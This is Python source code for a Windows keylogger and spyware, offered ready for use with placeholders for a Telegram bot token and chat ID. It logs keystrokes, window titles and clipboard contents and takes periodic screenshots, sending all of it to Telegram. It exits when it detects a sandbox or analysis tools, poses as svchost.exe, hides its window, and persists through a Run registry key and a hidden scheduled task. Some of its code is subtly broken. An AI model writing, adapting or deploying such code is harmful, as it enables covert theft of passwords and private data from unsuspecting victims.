import os, time, datetime, threading, requests, random, ctypes, sys, zlib, base64
from ctypes import wintypes
import winreg as reg
import psutil
import win32api, win32con, win32process
from PIL import ImageGrab
import win32com.client

# ================= OBFUSCATED CONFIG =================
TOKEN = base64.b64decode("DELETE ME AND PASTE HERE YOUR BASE64").decode()
CHAT = base64.b64decode("DELETE ME AND PASTE HERE YOUR BASE64").decode()
INTERVAL = random.randint(240, 420)
SS_ENABLED = True
SS_INTERVAL = random.randint(35, 75)
JITTER = True
PERSIST = True
ANTI_DEBUG = True
MASQUERADE = True
# ===================================================

log_buffer = ""
last_clip = ""
ss_count = 0
start_ts = time.time()
user32 = ctypes.windll.user32
kernel32 = ctypes.windll.kernel32

def junk():
    for _ in range(random.randint(5,15)):
        _ = random.random() * zlib.crc32(os.urandom(8))

def is_sandbox():
    if not ANTI_DEBUG: return False
    try:
        if psutil.cpu_count() < 4 or psutil.virtual_memory().total < 8e9:
            return True
        for proc in psutil.process_iter(['name']):
            if any(x in proc.info['name'].lower() for x in ['vbox','vmware','wireshark','fiddler','procmon']):
                return True
    except: pass
    return False

def masquerade_process():
    if not MASQUERADE: return
    try:
        hwnd = kernel32.GetCurrentProcess()
        win32process.SetProcessPriorityBoost(hwnd, True)
        ctypes.windll.kernel32.SetConsoleTitleW("svchost.exe")
    except: pass

def add_persistence():
    if not PERSIST: return
    try:
        exe = sys.executable if getattr(sys, 'frozen', False) else __file__
        reg_key = reg.OpenKey(reg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, reg.KEY_SET_VALUE)
        reg.SetValueEx(reg_key, "WindowsCore32", 0, reg.REG_SZ, f'"{exe}"')
        reg.CloseKey(reg_key)
        
        # Task Scheduler fallback
        scheduler = win32com.client.Dispatch('Schedule.Service')
        scheduler.Connect()
        task = scheduler.NewTask(0)
        trigger = task.Triggers.Create(1)  # TASK_TRIGGER_LOGON
        trigger.Enabled = True
        action = task.Actions.Create(0)
        action.Path = exe
        task.Settings.Hidden = True
        folder = scheduler.GetFolder('\\')
        folder.RegisterTaskDefinition("WindowsCoreUpdate", task, 6, None, None, 0)
    except: pass

def send_telegram(text, photo=None):
    try:
        junk()
        url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
        requests.post(url, data={"chat_id": CHAT, "text": text, "parse_mode": "HTML"}, timeout=12)
        
        if photo and os.path.exists(photo):
            url2 = f"https://api.telegram.org/bot{TOKEN}/sendPhoto"
            with open(photo, "rb") as f:
                requests.post(url2, data={"chat_id": CHAT}, files={"photo": f}, timeout=20)
            try: os.remove(photo)
            except: pass
    except: pass

def get_active_window():
    try:
        hwnd = user32.GetForegroundWindow()
        length = user32.GetWindowTextLengthW(hwnd) + 1
        buffer = ctypes.create_unicode_buffer(length)
        user32.GetWindowTextW(hwnd, buffer, length)
        return buffer.value.strip() or "Unknown"
    except:
        return "System"

def low_level_key_callback(nCode, wParam, lParam):
    global log_buffer, last_clip
    if nCode == 0 and wParam in (0x0100, 0x0104):
        vk = ctypes.cast(lParam, ctypes.POINTER(ctypes.c_uint)).contents.value
        if 0x20 <= vk <= 0x7E:
            char = chr(vk)
        else:
            char = f"[VK_{vk}]"
        
        ts = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        win = get_active_window()
        log_buffer += f"[{ts}] [{win}] {char}\n"
        
        if len(log_buffer) > 1800:
            flush_log()
    
    # Clipboard check
    try:
        clip = ctypes.windll.user32.GetClipboardOwner()
        if clip:
            newclip = win32api.GetClipboardData()
            if newclip and newclip != last_clip:
                log_buffer += f"[{datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] [CLIPBOARD] {newclip.decode(errors='ignore')}\n"
                last_clip = newclip
    except: pass
    
    return user32.CallNextHookEx(None, nCode, wParam, lParam)

def flush_log():
    global log_buffer
    if not log_buffer.strip(): return
    header = f"<b>🔴 LIVE REPORT</b>\n"
    header += f"Host: <code>{os.getenv('COMPUTERNAME')}</code>\n"
    header += f"Uptime: <code>{int((time.time()-start_ts)/60)}m</code>\n\n"
    send_telegram(header + log_buffer)
    log_buffer = ""

def screenshot_thread():
    global ss_count
    while True:
        if SS_ENABLED:
            try:
                img = ImageGrab.grab()
                path = f"cache_{ss_count}.jpg"
                img.save(path, quality=55, optimize=True)
                send_telegram(f"📸 Capture #{ss_count}", path)
                ss_count += 1
            except: pass
        time.sleep(SS_INTERVAL + (random.random()*15 if JITTER else 0))

def main():
    if is_sandbox() and ANTI_DEBUG:
        sys.exit(0)
    
    masquerade_process()
    add_persistence()
    junk()
    
    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except: pass
    
    # Install low-level hook
    hook = ctypes.CFUNCTYPE(ctypes.c_int, ctypes.c_int, ctypes.c_int, ctypes.POINTER(ctypes.c_void_p))(low_level_key_callback)
    hhook = user32.SetWindowsHookExA(2, hook, win32api.GetModuleHandle(None), 0)
    
    threading.Thread(target=screenshot_thread, daemon=True).start()
    threading.Thread(target=lambda: [time.sleep(INTERVAL + random.randint(-30,45)), flush_log(), random.sleep(random.uniform(0.3,2.1))] * 999, daemon=True).start()
    
    msg = win32api.GetMessage(None, 0, 0)
    while msg:
        win32api.TranslateMessage(msg)
        win32api.DispatchMessage(msg)
        msg = win32api.GetMessage(None, 0, 0)

if __name__ == "__main__":
    main()
